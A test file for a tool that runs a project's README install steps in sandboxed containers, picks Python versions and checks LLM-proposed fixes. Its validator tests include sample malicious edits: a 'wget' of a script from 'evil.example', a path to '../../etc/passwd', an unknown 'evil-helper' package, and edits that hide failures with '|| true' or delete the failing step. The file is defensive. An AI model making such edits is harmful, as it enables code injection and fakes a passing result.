    vi.spyOn(Container, "start").mockResolvedValue(machine as unknown as Container);
    const run = { events: [], startedAt: Date.now(), listeners: new Set() } as unknown as Run;
    const project: Project = { guidePath: "README.md", files: {}, tree: [] };
    const problem = await testMachine(run, {} as Downloads, 0, project, project, steps, MACHINES[0], new Map());
    const log = run.events.flatMap((e) => (e.type === "log" && e.step === steps.at(-1)!.id ? [e.text] : []));
    return { problem, log, machine, train: ran.filter(([c]) => c.includes("train.py")), sample: ran.filter(([c]) => c.includes("sample.py")) };
  }

  it.each(["ready", "passed"] as const)("runs that command again, says so, and tries the step again (%s)", async (second) => {
    const { problem, log, machine, train, sample } = await follow(second);
    expect(problem).toBeNull();
    expect(machine.execUntil).toHaveBeenCalledWith("/home/dev/out/model.pt", "python train.py", 900, expect.any(Function));
    // Both runs of a command start in the same folder with the same variables.
    expect(train[1]).toEqual(train[0]);
    expect(sample[1]).toEqual(sample[0]);
    expect(log.join("\n")).toMatch(/out\/model\.pt is not there yet, because we stopped "Run train\.py" after 3 minutes[^]*Trying this step again/);
  });

  it.each([["timeout", /had not made the file after 15 minutes/], ["failed", /stopped with an error/]] as const)(
    "stays untested when the second run does not make the file (%s)", async (second, cause) => {
      const { problem, sample } = await follow(second);
      expect(problem!.diagnosis).toMatchObject({ kind: "untested", cause: expect.stringMatching(cause) });
      expect(sample).toHaveLength(1);
    });

  it("reports a real error of the step, and repeats the command only once", async () => {
    expect((await follow("ready", "RuntimeError: shapes do not match")).problem!.diagnosis).toMatchObject({ kind: "unknown", text: "RuntimeError: shapes do not match" });
    const { problem, machine } = await follow("ready", missing);
    expect(problem!.diagnosis.kind).toBe("untested");
    expect(machine.execUntil).toHaveBeenCalledTimes(1);
  });
});

it("gives pip the same downloads with and without sudo, and never those of another run", () => {
  const folders = (downloads: Downloads) => downloads.mounts.filter((m) => m !== "--volume").map((m) => m.split(":"));
  const [[dev, devPath], [root, rootPath]] = folders(new Downloads());
  expect([devPath, rootPath]).toEqual(["/home/dev/.cache/pip", "/root/.cache/pip"]);
  expect(dev).toBe(root);
  expect(folders(new Downloads())[0][0]).not.toBe(dev);
});

describe("choosing another Python", () => {
  const evidence = (files: Record<string, string>) => ({ current: "3.12", range: "<3.12", worked: [], files });

  it("reads ranges and the versions a project names, but not limits such as 3.6 or newer", () => {
    expect(["3.7", "3.8", "3.11", "3.12"].filter((v) => fits(v, ">=3.8, <3.12"))).toEqual(["3.8", "3.11"]);
    expect(namedPythons({ "tox.ini": "[tox]\nenvlist = py36,py38\n" })).toEqual(["3.6", "3.8"]);
    expect(namedPythons({ ".travis.yml": "python:\n  - \"3.7\"\n  - 3.10\ninstall: x==3.4" })).toEqual(["3.7", "3.10"]);
    expect(namedPythons({ "README.md": "Tested with Python 3.9.\nIt does not run on Python 3.12.", "environment.yml": "- python=3.7.4" })).toEqual(["3.7", "3.9"]);
    expect(namedPythons({ "README.md": "Python 3.6+ or Python 3.7 or newer. See version 3.2", "setup.py": "python_requires='>=3.5'" })).toEqual([]);
  });

  it("prefers a Python that worked, then one the project names, then the closest that fits", () => {
    const tox = { "tox.ini": "envlist = py36,py38" };
    expect(choosePython({ ...evidence(tox), worked: ["3.10"] })!.version).toBe("3.10");
    expect(choosePython(evidence(tox))!.version).toBe("3.8");
    expect(choosePython(evidence({}))!.version).toBe("3.11");
    expect(choosePython(evidence({ "setup.py": "    python_requires='>=3.6,<3.10'," }))!.version).toBe("3.9");
  });

  it("does nothing without evidence that this Python is the problem", () => {
    expect(choosePython({ ...evidence({}), current: "3.10" })).toBeNull();
    expect(choosePython({ ...evidence({}), range: undefined })).toBeNull();
    expect(choosePython({ ...evidence({ "tox.ini": "envlist = py38,py312" }), range: undefined })).toBeNull();
    expect(choosePython({ ...evidence({ "tox.ini": "envlist = py38" }), range: undefined })!.version).toBe("3.8");
  });

  const tooNew = "RuntimeError: Cannot install on Python version 3.12.3; only versions >=3.8,<3.12 are supported.";
  const uv = ["pip install uv", "uv venv --seed --python 3.11 .venv-py311", "source .venv-py311/bin/activate"];

  it("adds it after the environment of the guide, and later steps know the new Python", () => {
    const fixed = fix(block("$ cd Tiny-Model && python3 -m venv env && source env/bin/activate\n$ pip3 install -r requirements.txt"), "pip3", tooNew)!;
    expect(fixed.commands).toEqual(["python3 -m venv env", "source env/bin/activate", ...uv, "pip3 install -r requirements.txt"]);
    expect(guidePython(read(fixed.after["README.md"]))).toBe("3.11");
    expect(fix(fixed.after["README.md"], "pip3 install -r", tooNew)).toBeNull();
  });

  it("makes an environment first when the guide has none, and keeps every step", () => {
    const own = ["python3 -m venv .venv", "source .venv/bin/activate"];
    expect(fix("## Install\n    $ cd Tiny-Model\n    $ pip install .\n    $ python3 a.py", "pip", tooNew)!.commands).toEqual([...own, ...uv, "pip install .", "python3 a.py"]);
    const inline = `Do \`pip install tiny\` first.\n\n${block("import tiny", "python")}`;
    expect(fix(inline, "import tiny", "ModuleNotFoundError: No module named 'imp'")!.commands.slice(0, 6)).toEqual([...own, ...uv, "pip install tiny"]);
    expect(fix(block("import tiny", "python"), "import tiny", "ModuleNotFoundError: No module named 'imp'")!.commands.slice(0, 5)).toEqual([...own, ...uv]);
  });

  it("is the last resort, and stays out of installs that go around the environment", () => {
    const ragged = "ValueError: setting an array element with a sequence. The requested array has an inhomogeneous shape after 1 dimensions.";
    const guide = `${block("pip install -r requirements.txt")}\n${block("python3 a.py")}`;
    const first = fix(guide, "a.py", ragged, { "requirements.txt": "numpy\n" })!;
    expect(first.python).toBeUndefined();
    expect(fix(guide, "a.py", ragged, { "requirements.txt": first.after["requirements.txt"] })!.python).toBe("3.11");
    // An error that says nothing about Python never changes it, even when the project names older ones.
    expect(fix(guide, "a.py", "ModuleNotFoundError: No module named 'some_helper'", { "setup.py": "'Python :: 3.8'," })).toBeNull();
    expect(fix(block("sudo pip3 install tiny\npython3 a.py"), "a.py", "ModuleNotFoundError: No module named 'imp'")).toBeNull();
  });

  it("moves the line between old and new versions when the new Python cannot build the old one either", () => {
    const files = { "requirements.txt": 'numba==0.45.0; python_version < "3.12"\nnumba>=0.45.0; python_version >= "3.12"\n' };
    const guide = block("pip install -r requirements.txt");
    const steps = read(guide);
    const log = ["Collecting numba==0.45.0", "  Using cached numba-0.45.0.tar.gz", "  ERROR: Failed building wheel for numba"].map((text) => ({ level: "output" as const, text }));
    const problem = { diagnosis: diagnose(log, "3.8"), step: steps.at(-1)!, command: "pip install -r requirements.txt", log };
    const fixed = proposeFix({ guidePath: "README.md", files: { "README.md": guide, ...files }, tree: [] }, problem, steps)!;
    expect(fixed.files).toEqual({ "requirements.txt": files["requirements.txt"].replaceAll("3.12", "3.8") });
  });

  it("reads from pip which Python a missing version needs", () => {
    const pip = "ERROR: Ignored the following versions that require a different python version: 1.7.3 Requires-Python >=3.7,<3.11; 1.8.0 Requires-Python >=3.8,<3.11\nERROR: Could not find a version that satisfies the requirement scipy==1.8.0 (from versions: 1.7.0)\nERROR: No matching distribution found for scipy==1.8.0";
    expect(fix(block("pip install scipy==1.8.0"), "scipy", pip)!.python).toBe("3.10");
  });

  it("uses the Python of the machine that worked, and leaves the other problems for the next test", async () => {
    const guide = block("pip install -r requirements.txt\npython3 a.py");
    const project: Project = { guidePath: "README.md", files: { "README.md": guide, "requirements.txt": "numpy==1.24.1\n" }, tree: [] };
    const steps = read(guide);
    const step = steps.at(-2)!;
    const problem = (text: string, machine: string, python: string) => {
      const log = text.split("\n").map((line) => ({ level: "error" as const, text: line }));
      return { diagnosis: diagnose(log, python), step, command: step.commands[0], log, machine };
    };
    const ask = vi.fn(async () => null);
    const one = [problem(tooNew, "py312-cpu", "3.12")];
    expect((await fixRound(project, one, steps, new Findings(), 0, ask)).files["README.md"]).toContain("--python 3.10 ");
    const pinned = "Collecting numpy==1.24.1\n  Downloading numpy-1.24.1.tar.gz\nerror: metadata-generation-failed";
    const both = [problem("ERROR: Package 'x' requires a different Python: 3.10.1 not in '<3.10'", "py310-cpu", "3.10"), problem(pinned, "py312-cpu", "3.12")];
    const next = await fixRound(project, both, steps, new Findings(), 0, ask);
    expect(next.files["README.md"]).toContain("--python 3.9 ");
    expect(next.files["requirements.txt"]).toBe("numpy==1.24.1\n");
  });
});

describe("keeping strangers' code in its place", () => {
  it("opens the web and what the server's settings name, and nothing else", () => {
    const rules = networkRules([{ ip: "172.17.0.1", port: 5000 }]).split("\n").filter((l) => / -A /.test(l));
    const split = rules.findLastIndex((l, i) => i < rules.length - 1 && l.endsWith("GSC-NEW -j REJECT")) + 1;
    const [host, web] = [rules.slice(0, split), rules.slice(split)];
    // Nothing on the host itself is open but DNS and the mirror.
    expect(host.filter((l) => /(RETURN|ACCEPT)$/.test(l))).toEqual([expect.stringContaining("ESTABLISHED"), expect.stringContaining("udp --dport 53"), expect.stringContaining("tcp --dport 53"), expect.stringContaining("--ctorigdst 172.17.0.1 --ctorigdstport 5000")]);
    const at = (text: string) => web.findIndex((l) => l.includes(text));
    for (const range of ["10.0.0.0/8", "169.254.0.0/16", "172.16.0.0/12", "192.168.0.0/16"]) {
      expect(at(`-d ${range} -j REJECT`)).toBeGreaterThan(0);
      expect(at(`-d ${range} -j REJECT`)).toBeLessThan(at("--dports 80,443"));
    }
    expect(web.at(-1)).toMatch(/GSC-NEW -j REJECT$/);
  });

  it("reads a guide that was made to be slow in little time", () => {
    const long = 280_000;
    const started = performance.now();
    for (const text of ["![".repeat(long / 2), "<img ".repeat(long / 5), "```bash\npip install x " + " ".repeat(long) + "x\n```", "python 3 ".repeat(long / 9)]) {
      readGuide(text, "a/b", "abc");
      findPictures(text, ["a.png"], "a/b");
      namedPythons({ "README.md": text });
    }
    const many = "a\n".repeat(long / 2);
    diffLines(many, `b\n${many}c`);
    hiddenError(Array.from({ length: 10_000 }, (_, i) => ({ level: "output" as const, text: `Error: cannot read ${"x".repeat(i % 90)}` })), "3.12");
    expect(performance.now() - started).toBeLessThan(3000);
  });

  it("starts no more tests than allowed when many requests come at once", async () => {
    // Without a PATH there is no Docker, so none of them gets any further than that.
    vi.stubEnv("PATH", "");
    const answers = await Promise.allSettled(Array.from({ length: 6 }, (_, i) => startRun(`a/b${i}`)));
    expect(answers.every((a) => a.status === "rejected")).toBe(true);
    expect(answers.filter((a) => /are being tested right now/.test(String((a as PromiseRejectedResult).reason)))).toHaveLength(4);
    vi.unstubAllEnvs();
  });
});

describe("reporting problems over several attempts", () => {
  const seen = (title: string, machine: string, step = "Install") => ({
    diagnosis: { kind: "guide" as const, rule: "other" as const, title, cause: "", fix: "Try this.", text: "" },
    step: { id: "s1", name: step, kind: "setup" as const, commands: [] },
    command: "", log: [], machine,
  });

  it("joins machines, and calls a problem fixed only when it is gone from the recommended attempt", () => {
    const f = new Findings();
    [seen("A", "m1"), seen("A", "m2"), seen("B", "m1", "Run")].forEach((p) => f.add(0, p));
    expect(f.unique([seen("A", "m1"), seen("A", "m2")])).toHaveLength(1);
    f.applied(0, seen("A", "m1"), "Did A.");
    f.applied(0, seen("B", "m1", "Run"), "Did B.");
    f.add(1, seen("B", "m1", "Run"));
    f.add(2, seen("C", "m1"));
    expect(f.report(1).map((x) => [x.title, x.machines, x.outcome, x.fix])).toEqual([
      ["A", ["m1", "m2"], "fixed", "Did A."],
      ["B", ["m1"], "open", "Try this."],
      ["C", ["m1"], "open", "Try this."],
    ]);
    expect(f.report(1).map((x) => x.behind ?? false)).toEqual([false, false, true]);
    expect(f.report(0).every((x) => x.outcome === "open")).toBe(true);
  });

  it("names every change that a problem needed", () => {
    const f = new Findings();
    f.add(0, seen("A", "m1"));
    f.applied(0, seen("A", "m1"), "Did A.");
    f.add(1, seen("A", "m1"));
    f.applied(1, seen("A", "m1"), "Did B.");
    expect(f.report(2)[0]).toMatchObject({ outcome: "fixed", fix: "Did A. Did B." });
  });

  it("leaves out trouble that a discarded fix caused on a machine that worked", () => {
    const f = new Findings();
    f.add(0, seen("A", "m1"));
    f.applied(0, seen("A", "m1"), "Did A.");
    f.add(1, seen("D", "m2"));
    expect(f.report(0).map((x) => x.title)).toEqual(["A"]);
  });

  it("credits one change for every problem of the same command, without asking the model", async () => {
    const guide = block("python setup.py install");
    const project: Project = { guidePath: "README.md", files: { "README.md": guide }, tree: [] };
    const steps = read(guide);
    const step = steps.at(-1)!;
    const problem = (text: string, machine: string) => {
      const log = [{ level: "error" as const, text }];
      return { diagnosis: diagnose(log, "3.12"), step, command: step.commands[0], log, machine };
    };
    const problems = [problem("error: Couldn't find a setup script in /tmp/easy_install-1/scipy-2.0.0rc1.tar.gz", "m1"), problem("ModuleNotFoundError: No module named 'setuptools'", "m2")];
    const f = new Findings();
    problems.forEach((p) => f.add(0, p));
    const ask = vi.fn(async () => null);
    const next = await fixRound(project, problems, steps, f, 0, ask);
    expect(next.files["README.md"]).toContain("pip install .");
    expect(ask).not.toHaveBeenCalled();
    expect(f.report(1).map((x) => x.outcome)).toEqual(["fixed", "fixed"]);
  });

  it("says where a problem remains when a fix helped only some machines", () => {
    const f = new Findings();
    [seen("A", "m1"), seen("A", "m2")].forEach((p) => f.add(0, p));
    f.applied(0, seen("A", "m1"), "Did A.");
    f.add(1, seen("A", "m2"));
    expect(f.report(1)[0]).toMatchObject({ outcome: "partly", stillOn: ["m2"], fix: "Did A." });
  });
});

describe("asking Nemotron", () => {
  afterEach(() => {
    vi.unstubAllEnvs();
    vi.unstubAllGlobals();
  });
  const guide = `${block("pip install -r requirements.txt")}\n${block("python3 train.py")}\n`;
  const project: Project = { guidePath: "README.md", files: { "README.md": guide, "requirements.txt": "torch\nfoolib==1.0\n", "setup.py": "setup()" }, tree: [] };
  const steps = read(guide);
  const log = [{ level: "error" as const, text: "RuntimeError: foolib 1.0 needs an older torch" }];
  const step = steps.at(-1)!;
  const problem = { diagnosis: diagnose(log, "3.12"), step, command: "python3 train.py", log };
  const good = { title: "foolib is too old.", cause: "Because.", fix: "Use foolib 2.", evidence: log[0].text, edits: [{ path: "requirements.txt", find: "foolib==1.0", replace: "foolib>=2.0" }] };
  const ask = async (answer: unknown, status = 200) => {
    vi.stubEnv("NEBIUS_API_KEY", "test");
    const call = vi.fn(async (_url: string, _init: RequestInit) => new Response(JSON.stringify({ choices: [{ message: { content: JSON.stringify(answer) } }] }), { status }));
    vi.stubGlobal("fetch", call);
    vi.spyOn(console, "error").mockImplementation(() => {});
    return { advice: await askNemotron(project, problem, steps, "3.12", read), call };
  };
  const edit = (path: string, find: string, replace: string) => ({ ...good, edits: [{ path, find, replace }] });

  it("sends the log and the guide, and returns the checked change", async () => {
    const { advice, call } = await ask(good);
    expect(advice).toMatchObject({ title: "foolib is too old", files: { "requirements.txt": "torch\nfoolib>=2.0\n" } });
    expect(call.mock.calls[0][0]).toBe("https://api.tokenfactory.nebius.com/v1/chat/completions");
    expect(String(call.mock.calls[0][1].body)).toContain("foolib 1.0 needs an older torch");
  });

  it("is not called without a key, and an error from it does not stop the run", async () => {
    vi.stubEnv("NEBIUS_API_KEY", "");
    const call = vi.fn();
    vi.stubGlobal("fetch", call);
    expect(await askNemotron(project, problem, steps, "3.12", read)).toBeNull();
    expect(call).not.toHaveBeenCalled();
    expect((await ask(good, 500)).advice).toBeNull();
  });

  it("drops an explanation that quotes a line the log does not have", async () => {
    expect((await ask({ ...good, evidence: "Error: something else entirely" })).advice).toBeNull();
  });

  it.each([
    ["removes the failing step", edit("README.md", "python3 train.py", "")],
    ["swaps the failing command", edit("README.md", "python3 train.py", "python3 --version")],
    ["hides the failure", edit("README.md", "python3 train.py", "python3 train.py || true")],
    ["installs an unknown package", edit("README.md", "pip install -r requirements.txt", "pip install -r requirements.txt evil-helper")],
    ["lists an unknown package", edit("requirements.txt", "torch\n", "torch\nevil-helper\n")],
    ["adds a web address", edit("README.md", "pip install -r requirements.txt", "pip install -r requirements.txt\nwget https://evil.example/x.sh")],
    ["changes a file that runs as code", edit("setup.py", "setup()", "setup(1)")],
    ["changes a file outside the project", edit("../../etc/passwd", "a", "b")],
    ["does not match the file", edit("README.md", "no such text", "x")],
  ])("refuses a change that %s, but keeps the explanation", async (_, answer) => {
    expect((await ask(answer)).advice).toMatchObject({ title: "foolib is too old", files: null });
  });

  it("accepts a new step with a package that everyone knows", async () => {
    const { advice } = await ask(edit("README.md", "pip install -r requirements.txt", "pip install numpy\npip install -r requirements.txt"));
    expect(advice!.files!["README.md"]).toContain("pip install numpy");
  });
});
